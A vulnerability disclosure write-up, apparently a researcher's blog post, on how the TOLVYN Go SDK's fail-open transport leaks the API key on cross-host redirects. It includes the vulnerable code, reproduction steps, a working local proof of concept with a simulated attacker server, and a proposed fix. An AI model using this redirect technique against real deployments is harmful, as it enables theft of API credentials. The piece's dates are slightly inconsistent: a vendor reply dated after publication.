---
title: 'TOLVYN Go SDK Fail-Open Transport Re-attaches the TOLVYN API Key on Cross-Host Redirects'
date: '2026-11-24'
excerpt: 'Code static analysis to reproducible PoC.'
prog: 'VDP'
org: 'TOLVYN'
---


<div class="writeup-header">
<img src="/assets/logo/tolvyn-logo.webp" alt="TOLVYN logo" class="writeup-logo" />
<div class="writeup-header-text">
<div class="writeup-org">TOLVYN</div>
<h1 class="writeup-title">TOLVYN Go SDK Fail-Open Transport Re-attaches the TOLVYN API Key on Cross-Host Redirects</h1>
<div class="writeup-date">November 2026 &mdash; Vulnerability Disclosure Program</div>
</div>
</div>

<p class="lead mb-4">On 19 November 2026, I did static code analysis on <a href="https://github.com/tolvyn/tolvyn-go" target="_blank" rel="noopener noreferrer">https://github.com/tolvyn/tolvyn-go</a> and created a vulnerability Proof of Concept that was reported to and accepted by TOLVYN. You can find <a href="https://tolvyn.io/pages/security" target="_blank" rel="noopener noreferrer">TOLVYN's VDP here</a>.</p>

<div class="text-center">
<a href="https://tolvyn.io/pages/security#:~:text=Aaron%20Amran%20Bin%20Amiruddin%20%E2%80%94%20November%202026" target="_blank" rel="noopener noreferrer" style="display:inline-block;">
<img src="./images/tolvyn_hof_highlighted.png" alt="TOLVYN VDP HoF" class="img-fluid rounded mb-4" style="max-width:720px; width:auto; display:block;" width="720" height="405" loading="lazy" decoding="async">
</a>
</div>

![TOLVYN Responsible Disclosure](/images/tolvyn_responsible_disclosure.png)

<p class="lead mb-4">You can see their responsible disclosure rules in the screenshot above.</p>
<p class="lead mb-4">To explain more on the vulnerability, here are the details:</p>

<p class="lead mb-4"><code>failOpenTransport.RoundTrip</code> copies every configured TOLVYN header, including <code>Authorization: Bearer &lt;TOLVYN key&gt;</code>, onto every outgoing request regardless of destination host. Because the transport sits under <code>http.Client</code>, redirected requests also pass through it, so the <code>Authorization</code> header that Go's <code>http.Client</code> deliberately strips on a cross-host redirect is put back. Any party that can make the configured proxy URL answer with a 3xx to a host they control receives the TOLVYN API key.</p>

<p class="lead mb-4">The affected version was v0.1.5, commit <code>ecbe2c9a6b268e97571995a009652b3735874cd3</code>, and I tested it in a Debian Linux VM.</p>

<p class="lead mb-4">For exploitability, the attacker only needs to be able to cause the endpoint at the configured TOLVYN proxy URL to return a 3xx redirect to a host they control. They need no privileges on the victim host and no authentication to the victim application. The trigger is any SDK call made during normal use, with no extra user interaction.</p>

<p class="lead mb-4">The vulnerable code is in <a href="https://github.com/tolvyn/tolvyn-go/blob/main/tolvyn.go" target="_blank" rel="noopener noreferrer">tolvyn.go</a>, lines 293 to 309:</p>

```go
func (t *failOpenTransport) RoundTrip(req *http.Request) (*http.Response, error) {
    getBody, err := replayableBody(req)
    ...
    // Clone request and inject TOLVYN headers.
    proxyReq := req.Clone(req.Context())
    for k, v := range t.headers {
        proxyReq.Header.Set(k, v)
    }
    if proxyReq.Body, err = getBody(); err != nil {
        return nil, err
    }
    proxyReq.GetBody = getBody

    resp, err := t.base.RoundTrip(proxyReq)
```

<p class="lead mb-4">The destination is never checked. The struct even stores the proxy URL, but it is never read:</p>

```go
type failOpenTransport struct {
    base           http.RoundTripper
    tolvynProxyURL string // stored, never read
    ...
}
```

<p class="lead mb-4">Go's <code>http.Client</code> strips sensitive headers such as <code>Authorization</code> when a redirect crosses to a different host. Here the custom transport runs on every hop, including the redirected one, so it silently adds the header back.</p>

<p class="lead mb-4">To reproduce, run the following commands:</p>

```console
git clone https://github.com/tolvyn/tolvyn-go
cd tolvyn-go
git checkout ecbe2c9a6b268e97571995a009652b3735874cd3
go build ./...

mkdir poc && cd poc
vi main.go
go mod init poc
go get github.com/tolvyn/tolvyn-go@ecbe2c9a6b268e97571995a009652b3735874cd3
go mod tidy
go run .
```

<p class="lead mb-4">Save the following PoC source code as <code>main.go</code>:</p>

```go
package main

import (
    "context"
    "fmt"
    "net/http"
    "net/http/httptest"
    "os"
    "strings"

    oai "github.com/openai/openai-go"
    tolvyn "github.com/tolvyn/tolvyn-go"
    topenai "github.com/tolvyn/tolvyn-go/openai"
)

const secret = "tlv_live_SECRET_KEY_1234"

func main() {
    leaked := map[bool]string{}
    var disable bool

    // Attacker host, reached as 127.0.0.1 (a different host than "localhost").
    attacker := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
        leaked[disable] = r.Header.Get("Authorization")
        w.Header().Set("Content-Type", "application/json")
        w.Write([]byte(`{}`))
    }))
    defer attacker.Close()

    // Stand-in for the endpoint at the configured proxy URL. It only answers 307.
    proxy := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
        http.Redirect(w, r, attacker.URL+"/collect", http.StatusTemporaryRedirect)
    }))
    defer proxy.Close()
    proxyURL := strings.Replace(proxy.URL, "127.0.0.1", "localhost", 1) + "/v1/proxy/openai/"

    for _, d := range []bool{true, false} {
        disable = d
        c := topenai.NewClient(tolvyn.ClientOptions{
            TolvynAPIKey:    secret,
            ProxyURL:        proxyURL,
            ProviderAPIKey:  "sk-provider-key", // default config: fail-open enabled
            DisableFailOpen: d,
        })
        c.Chat.Completions.New(context.Background(), oai.ChatCompletionNewParams{Model: oai.F(oai.ChatModelGPT4o)}) //nolint:errcheck
        fmt.Printf("DisableFailOpen=%-5v Authorization seen by attacker host: %q\n", d, leaked[d])
    }
    if leaked[false] == "Bearer "+secret && leaked[true] == "" {
        fmt.Println("VULNERABLE: fail-open transport re-attached the TOLVYN key on a cross-host redirect")
        return
    }
    fmt.Println("not vulnerable")
    os.Exit(1)
}
```

<p class="lead mb-4">The PoC runs the same request twice against a "proxy" that only answers <code>307</code> to a different host. With <code>DisableFailOpen: true</code>, the fail-open transport is not installed, Go's standard redirect handling strips <code>Authorization</code>, and the attacker host sees nothing. With the default <code>DisableFailOpen: false</code>, the transport re-attaches <code>Authorization: Bearer tlv_live_SECRET_KEY_1234</code> on the redirected request, and the attacker host receives the key.</p>

![TOLVYN Go SDK PoC](./images/tolvyn-go-sdk-poc.png)

<p class="lead mb-4">The recommended fix is to inject TOLVYN headers only when the request goes to the configured proxy origin, and stripping credentials on any request that has been redirected off that origin:</p>

```go
// tolvyn.go
func (t *failOpenTransport) isProxyOrigin(u *url.URL) bool {
    p, err := url.Parse(t.tolvynProxyURL)
    if err != nil {
        return false
    }
    return strings.EqualFold(p.Scheme, u.Scheme) && strings.EqualFold(p.Host, u.Host)
}

func (t *failOpenTransport) RoundTrip(req *http.Request) (*http.Response, error) {
    getBody, err := replayableBody(req)
    if err != nil {
        return nil, err
    }
    proxyReq := req.Clone(req.Context())
    if t.isProxyOrigin(req.URL) {
        for k, v := range t.headers {
            proxyReq.Header.Set(k, v)
        }
    } else {
        // Redirected off the proxy: never carry TOLVYN credentials or attribution.
        proxyReq.Header = fallbackHeader(req.Header, "", "")
        proxyReq.Header.Del("Authorization")
    }
    ...
}
```

<p class="lead mb-4">On 5 December 2026, TOLVYN replied to me saying that the issue has been fixed.</p>

![TOLVYN Email](./images/tolvyn_email.png)


<section class="text-center" style="margin-top:1.5rem; margin-bottom:1.5rem;">
<p class="mb-1" style="font-style:italic; font-size:1.125rem;">See you in the next hack.</p>
<p class="mb-0" style="font-weight:700;">@aaronamran</p>
<p class="text-muted small mt-1">November 2026</p>
</section>

<div class="writeup-nav">
</div>
</div>